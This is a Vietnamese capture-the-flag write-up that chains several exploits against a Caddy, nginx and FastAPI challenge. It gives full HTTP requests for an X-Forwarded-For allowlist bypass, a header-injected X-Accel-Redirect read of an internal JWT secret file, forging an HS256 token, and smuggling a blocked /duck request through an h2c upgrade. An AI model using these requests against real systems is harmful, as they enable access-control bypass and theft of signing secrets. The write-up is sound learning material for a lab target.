# Duck Smuzzle


## Tóm tắt exploit chain

~~~text
nginx:81 + spoofed X-Forwarded-For
  -> FastAPI allowlist bypass
  -> /openapi.json lộ password trong operationId
  -> response header injection
  -> X-Accel-Redirect đọc /private/.jwtenv
  -> forge HS256 JWT role=duck
  -> h2c upgrade qua Caddy
  -> HTTP/2 stream tới /duck vượt rule chặn theo path
~~~

## Kiến trúc và trust boundary

Ba hop xử lý client IP khác nhau:

| Thành phần | Hành vi liên quan |
| --- | --- |
| Caddy :80 | chặn <code>/duck*</code>, ghi đè <code>X-Forwarded-For</code>, bật h2c |
| nginx :81 | chặn <code>/duck</code>, prepend client IP vào XFF, có location <code>/private</code> internal |
| FastAPI | <code>fastapi-guard</code> chỉ cho IP <code>67.67.67.67</code>; tin entry đầu của XFF |

Vì Caddy ghi đè XFF, request phải đi thẳng nginx port 81. Nginx prepend IP thật ở cuối, nên header gửi bởi client vẫn là entry đầu mà FastAPI tin.

## 1. Bypass allowlist và xác minh

~~~http
GET /openapi.json HTTP/1.1
Host: target:81
X-Forwarded-For: 67.67.67.67
Connection: close
~~~

Control test cho kết quả:

~~~text
Không có X-Forwarded-For spoof  -> 403
X-Forwarded-For: 67.67.67.67    -> 200
~~~

Đây xác nhận đúng hop và đúng cách FastAPI lấy client IP trước khi chuyển sang bước tiếp theo.

## 2. Password nằm trong OpenAPI operationId

FastAPI tự sinh <code>operationId</code> từ tên function handler. Challenge đổi tên handler <code>/duck</code> thành một token ngẫu nhiên; schema public vô tình xuất token đó:

~~~json
{
  "paths": {
    "/duck": {
      "get": {
        "operationId": "d8XAO6H7enCGx5V4fWhsBvgztyPNEbKq"
      }
    }
  }
}
~~~

Giá trị này là tham số <code>password</code> được <code>/flag</code> và <code>/duck</code> kiểm tra.

## 3. X-Accel-Redirect thành file read

Route <code>/flag</code> nằm trong exclude path của guard và cho phép set response header. Với password ở trên, đặt header <code>X-Accel-Redirect</code> làm nginx nội bộ phục vụ location <code>/private</code>.

~~~http
GET /flag?password=d8XAO6H7enCGx5V4fWhsBvgztyPNEbKq&response.headers[X-Accel-Redirect]=/private HTTP/1.1
Host: target:81
X-Forwarded-For: 67.67.67.67
~~~

<code>/private</code> không thể gọi trực tiếp từ client vì nginx đánh dấu <code>internal</code>, nhưng header do upstream phát ra được nginx tin. Response trả file <code>.jwtenv</code>:

~~~text
JWT_SECRET=<signing-secret>
~~~

## 4. Forge JWT đúng claim

Token không cần nhiều payload; backend chỉ kiểm tra claim role:

~~~json
{"role":"duck"}
~~~

Ký header/payload bằng <code>HS256</code> và <code>JWT_SECRET</code> vừa đọc. Khi thử token ký bằng password từ schema hoặc chuỗi dev, backend trả <code>quack</code>; chỉ secret từ <code>.jwtenv</code> mới qua authorization.

## 5. h2c upgrade để đi qua path filter

Request HTTP/1.1 trực tiếp tới <code>/duck</code> bị Caddy và nginx chặn. Caddy lại chấp nhận upgrade h2c:

~~~http
GET / HTTP/1.1
Host: target
Connection: Upgrade, HTTP2-Settings
Upgrade: h2c
HTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA
~~~

Sau <code>101 Switching Protocols</code>, socket chuyển sang HTTP/2 cleartext. Stream HTTP/2 gửi phía trong mang toàn bộ dữ liệu cần thiết:

~~~text
:method: GET
:path: /duck?password=d8XAO6H7enCGx5V4fWhsBvgztyPNEbKq
x-forwarded-for: 67.67.67.67
cookie: role=<JWT HS256 forged>
~~~

Path matcher ở lớp HTTP/1.1 của Caddy không còn nhìn thấy request <code>/duck</code> bên trong tunnel. Đồng thời XFF trong stream không bị Caddy ghi đè, nên FastAPI vẫn coi request là từ IP allowlist.

## Dấu vết kiểm chứng

~~~text
[+] /openapi.json qua nginx + spoofed XFF: 200
[+] operationId lấy được password handler
[+] /private trả JWT_SECRET qua X-Accel-Redirect
[+] Caddy trả 101 Switching Protocols
[FLAG] v1t{wh0_smuggl3_my_403}
~~~

## Flag

~~~text
v1t{wh0_smuggl3_my_403}
~~~
